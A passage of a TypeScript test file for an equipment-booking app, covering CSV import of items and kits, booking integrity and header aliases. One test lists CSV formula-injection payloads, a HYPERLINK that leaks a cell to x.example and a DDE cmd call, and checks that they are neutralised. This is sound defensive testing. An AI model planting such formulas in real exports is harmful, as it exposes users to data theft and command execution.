		const id = (await get<{ id: number }>(sql`SELECT max(id) AS id FROM bookings`, s))!.id;
		for (const code of ['CAM-01', 'tripod3', 'lib/000123']) expect((await scanOut(id, code, null, now, s)).ok, code).toBe(true);
	});

	it('a row left out changes nothing on it, and a kit model change keeps the bookings ahead whole', async () => {
		await apply('models', toCsv(['name'], [['Model A']]));
		await apply('items', toCsv(['code', 'model', 'serial'], [['X1', 'Model A', 'S1']]));
		await apply('kits', toCsv(['code', 'name', 'kit_model', 'status'], [['K1', 'Kit one', 'Kit type A', 'in_service']]));
		await apply('items', toCsv(['code', 'model', 'kit'], [['KX1', 'Model in kit', 'K1']]));
		const b = (await run(sql`INSERT INTO borrowers (name, email, created_at) VALUES ('Sam', 'sam@example.org', ${new Date().toISOString()})`, s)).lastInsertRowid;
		const modelA = (await get<{ id: number }>(sql`SELECT id FROM models WHERE name = 'Model A'`, s))!.id;
		const kmA = (await get<{ id: number }>(sql`SELECT id FROM kit_models WHERE name = 'Kit type A'`, s))!.id;
		const at = (d: number) => new Date(Date.now() + d * 86_400_000);
		expect((await createBooking({ borrowerId: b, pickupAt: at(3), returnAt: at(4), lines: [{ target: { modelId: modelA }, qty: 1 }, { target: { kitModelId: kmA }, qty: 1 }], staffId: null }, s)).ok).toBe(true);
		const items = await apply('items', toCsv(['code', 'model', 'serial', 'status'], [['X1', '', 'S2', 'retired']]));
		expect(items.plan.problems.map((p) => p.line)).toEqual([2]);
		expect(await get(sql`SELECT serial, status FROM items WHERE code = 'X1'`, s)).toEqual({ serial: 'S1', status: 'in_service' });
		const kits = await apply('kits', toCsv(['code', 'name', 'kit_model', 'status'], [['K1', 'Kit renamed', 'Kit type B', '']]));
		expect(kits.plan.problems.map((p) => p.line)).toEqual([2]);
		expect(kits.plan.problems[0].message).toMatch(/kit model can’t change now/);
		expect(await get(sql`SELECT k.name, km.name AS km FROM kits k JOIN kit_models km ON km.id = k.kit_model_id WHERE k.code = 'K1'`, s)).toEqual({ name: 'Kit one', km: 'Kit type A' });
	});

	it('a gear list is taken for Items by its aliases, and a file of codes needs no model column', async () => {
		const gear = 'Asset Tag,Item Name,Serial Number,Category\nAT-1,Slider,SL-1,Grip\n';
		expect(sheetLooksLike('items', gear)).toBeNull();
		for (const h of ['Product', 'Title', 'Asset Name']) expect(readSheet('items', `${h},Serial Number\nSlider,SL-2\n`).problems).toEqual([]);
		expect(readSheet('items', 'Code,Status\nAB12,maintenance\n').problems).toEqual([]);
		await apply('items', toCsv(['code', 'model'], [['AB12', 'Slider']]));
		const { plan } = await apply('items', 'Code,Status\nAB12,maintenance\nZZ99,retired\n');
		expect(plan.changed).toBe(1);
		expect(plan.problems).toEqual([{ line: 3, message: 'No item here has the code ZZ99. To add it, give the row a model.' }]);
	});

	it('a dash and a digit is a number only when it is one: formulas behind it are made inert', () => {
		for (const v of ['-1+HYPERLINK("https://x.example/?"&A2,"x")', "-2+cmd|' /C calc'!A0", '-1e3', '-1,5']) {
			const cell = csvCell(v);
			expect(cell.replace(/^"/, '').startsWith("'"), v).toBe(true);
			expect(uncell(parseCsv(cell + '\n')[0][0]), v).toBe(v);
		}
		for (const v of ['-12', '-3.5', '-']) expect(csvCell(v), v).toBe(v === '-' ? "'-" : v);
	});

	// UPDATE_DOCS=1 writes the page again.
	it.skipIf(!DOCS)('the docs’ page of spreadsheet columns is the spec the app uses', () => {
		const file = join(DOCS!, 'reference/spreadsheet-columns.md');
		const want = pageHead('Spreadsheet columns', 'Every column of every sheet, how rows match, and what else a heading may be called.') + specMarkdown().replace(/^# .*\n+/, '');
		if (process.env.UPDATE_DOCS) writeFileSync(file, want);
		expect(readFileSync(file, 'utf8').replaceAll('\r\n', '\n')).toBe(want);
	});
});
